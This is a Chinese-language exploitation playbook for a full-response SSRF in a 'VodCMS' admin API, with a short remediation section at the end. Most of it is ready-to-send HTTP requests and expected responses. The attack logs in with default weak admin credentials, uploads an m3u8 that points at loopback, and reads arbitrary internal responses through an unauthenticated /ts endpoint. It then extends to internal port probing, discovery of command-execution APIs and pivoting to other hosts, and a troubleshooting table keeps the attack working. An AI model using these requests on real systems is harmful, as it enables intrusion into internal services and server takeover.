# VodCMS :8088 m3u8-probe 回显型 SSRF（读同机内网管理面）

> 代号：`/admin-api/v1/m3u8-probe/analyze` + `/admin-api/v1/m3u8-probe/{sessionId}/ts?u=`
> 归类：server-side request validation（SSRF，完整回显型）
> 影响：可读目标服务器回环/内网任意 HTTP 响应体；配合内网管理 API 可进一步提权（垂直访问边界被穿透）

## 0. 前置条件

- VodCMS 管理端 `http://<TARGET>:8088` 明文外网可达（同产品常见 :8088，:888/:8888 往往是面板/404）。
- **一个管理员会话**：`POST /admin-api/v1/auth/login` 用默认弱口令（`admin` / 同产品弱凭据条目里的默认口令）可拿到 HS384 JWT。
  该会话只用于 `analyze` 与 `upload`；**`/ts` 读取接口实测无需 Authorization**。
- `analyze` 要求目标是"合法 m3u8"：要么 URL 直接返回 m3u8 文本，要么自建一份 m3u8 放到目标站静态目录（`/uploads/` 可匿名访问）再让后端去抓。
- 执行机若有系统代理，必须 `curl --noproxy '*'`，否则拿到代理挑战页会造出假 200/假 JSON。

## 1. 取管理员 JWT

```http
POST /admin-api/v1/auth/login HTTP/1.1
Host: <TARGET>:8088
Content-Type: application/json

{"username":"admin","password":"<默认弱口令>"}
```

期望：`HTTP 200 {"code":0,"data":{"token":"eyJhbGciOiJIUzM4NCJ9..."}}`
→ `TOKEN=...`

## 2. 投放一份"指哪打哪"的播放列表

把任意目标 URL 写成唯一一个 segment，上传到站点静态目录（匿名可读，供后端抓取）：

```http
POST /admin-api/v1/upload HTTP/1.1
Host: <TARGET>:8088
Authorization: Bearer <TOKEN>
Content-Type: multipart/form-data; boundary=X

--X
Content-Disposition: form-data; name="file"; filename="p.m3u8"

#EXTM3U
#EXT-X-VERSION:3
#EXT-X-TARGETDURATION:10
#EXT-X-MEDIA-SEQUENCE:0
#EXTINF:10,
http://127.0.0.1:18089/
#EXT-X-ENDLIST
--X--
```

期望：`{"code":0,"data":{"url":"/uploads/<32hex>.m3u8"}}`

> 变体（免上传）：若后端"非法 m3u8"的报错 `msg` 里会带响应首段，可直接 `analyze` 任意 URL 从错误信息里读片段，但长度有限、且拿不到完整响应体，只作辅助判据。

## 3. analyze —— 让后端真实出站（SSRF 成立判定）

```http
POST /admin-api/v1/m3u8-probe/analyze HTTP/1.1
Host: <TARGET>:8088
Authorization: Bearer <TOKEN>
Content-Type: application/json

{"url":"http://<TARGET>:8088/uploads/<32hex>.m3u8"}
```

期望：
```json
{"code":0,"data":{"sessionId":"6a03db4c3d8848b2b337c6c3054473a5",
 "blocks":[{"firstTsBytes":1772,"firstTsMd5":"b9c8c06595a0ee24f84671150991830a"}]}}
```

判据：`firstTsBytes > 0` 且 md5 稳定 —— 说明**目标服务器自己**去 GET 了那一条 segment（此处即 `127.0.0.1:18089/`，1772 字节），出站发生在服务端而非客户端。

## 4. 回显读取任意 http(s) URL 的响应体

```http
GET /admin-api/v1/m3u8-probe/<sessionId>/ts?u=http%3A%2F%2F127.0.0.1%3A18089%2F HTTP/1.1
Host: <TARGET>:8088
```

期望：`HTTP 200 Content-Type: video/mp2t Content-Length: 1772`，body 为原目标的 HTML：
```html
<!DOCTYPE html><html lang="zh-CN">...<title>OpsDesk</title>...
```

即：**同机仅监听 127.0.0.1 的内网管理系统首页被逐字节回吐。**

### 可继续做

- 读内网后台各路由：`u=http://127.0.0.1:18089/admin` → 200 / 1574B `<title>OpsDesk 后台</title>`。
- 读前端 JS 拿接口清单：`u=http://127.0.0.1:18089/static/admin.js?v=18`（本例暴露 `/api/admin/servers/{key}/install-key`、`/api/admin/tickets/{no}/decide|retry` 等命令执行 API）。
- 内网资产/端口 oracle：`u=http://127.0.0.1:3306/`、`u=http://127.0.0.1:6379/` 等，按返回码/长度/耗时区分开放与关闭（注意只适合 HTTP 面；MySQL/Redis 协议面只能靠连接错误差异判断）。
- 跨主机：`u=http://10.x.x.x:port/`、`u=http://<内网主机名>:port/`，同样由目标出口发起。

## 5. 失败与常见原因

| 现象 | 原因 |
|---|---|
| `analyze` 回 `"fetch playlist HTTP 403"` | 目标出口访问该外网域名被白名单/风控拦（本例打目标自身公网域名也 403）。**回环/内网面不受影响**，别据此判死。 |
| `analyze` 回 playlist 解析失败 | segment URL 不是合法 http(s)，或 m3u8 语法不对（缺 `#EXT-X-ENDLIST`/`#EXTINF`）。 |
| `blocks` 为 null / `firstTsBytes:0` | 后端连不上 segment（端口关/超时）。此时换死地址做基线，比对耗时。 |
| `/ts?u=` 回 404/空 | `sessionId` 过期或不存在；重新 `analyze` 拿新的 sid。 |
| 拿到代理页/假 JSON | 本机没加 `--noproxy '*'`。 |
| 127.0.0.1 不通但内网 IP 通 | 出站可能被丢进独立容器/网络命名空间，先扫同网段再判。 |

## 6. 定性与影响

- 该功能本意是"上传前校验 m3u8 可播放性"，属于**参数校验缺失 + 出站地址未做白/黑名单**。
- 实际后果不止"探测"：`/ts` 侧把任意 URL 响应体当成视频分片回吐，形成**完整回显型 SSRF**，可直接读取**不对外监听**的内网管理面，进而触达其命令执行类 API —— 即从"Web 应用漏洞"跨到"内网/服务器控制面"。
- 修复建议（报告口径）：analyze 与 ts 两侧都要做 URL 白名单（限同站 /uploads、禁 IP 字面量与回环/私网段）、禁止重定向跟随、`/ts` 必须绑定会话与授权、限制响应大小与 Content-Type。